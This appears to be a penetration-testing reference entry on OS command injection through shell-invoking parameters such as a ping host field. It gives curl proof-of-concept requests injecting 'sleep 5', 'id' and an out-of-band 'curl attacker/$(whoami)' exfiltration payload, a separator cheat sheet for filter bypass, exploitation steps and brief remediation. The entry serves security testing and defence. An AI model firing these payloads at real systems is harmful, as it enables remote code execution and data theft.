---
title: Command Injection (Semicolon / Backtick / $() and Blind Out-of-Band)
cve: None (implementation flaw)
severity: critical
cvss: 9.1
product: Any feature that invokes a shell (ping/traceroute/conversion/compression)
versions: Any
ports: 80, 443
keywords: command injection, rce, ping, backtick, blind, shell
entry: Parameter concatenated into system/exec/popen
verified: false
sources: Compiled from public sources (implementation flaw category)
---

## Fingerprinting

- Parameters like `host/ip/url/path`, with features such as network diagnostics, image conversion, backup compression;
- Response time varies with input (`sleep`).

## Prerequisites

- Parameter reaches a shell (not using an argument array).

## PoC

```bash
# 1) Time-based blind detection (most reliable, no state change)
curl -s -o /dev/null -w '%{time_total}\n' 'https://target/api/ping' \
  --data-urlencode 'host=127.0.0.1; sleep 5'
# ≥5s = hit

# 2) Echo verification
curl -s 'https://target/api/ping' --data-urlencode 'host=127.0.0.1; id'
# Verdict: uid= returned = RCE

# 3) No echo → out-of-band
curl -s 'https://target/api/ping' --data-urlencode 'host=127.0.0.1; curl attacker/$(whoami)'
```

```bash
# 4) Separator cheat sheet (try one by one when filtered)
#   ;  |  ||  &  &&  `cmd`  $(cmd)  %0a  \n
```

## Exploitation Steps

1. First confirm with `sleep 5`;
2. Then check echo with `id`;
3. Confirm out-of-band (curl/nslookup);
4. Evidence: timing comparison + echo output.

## Remediation and Mitigation

- Use argument arrays (no shell); whitelist validation of host; sandboxed execution.

## References

- OWASP Command Injection; CWE-78.
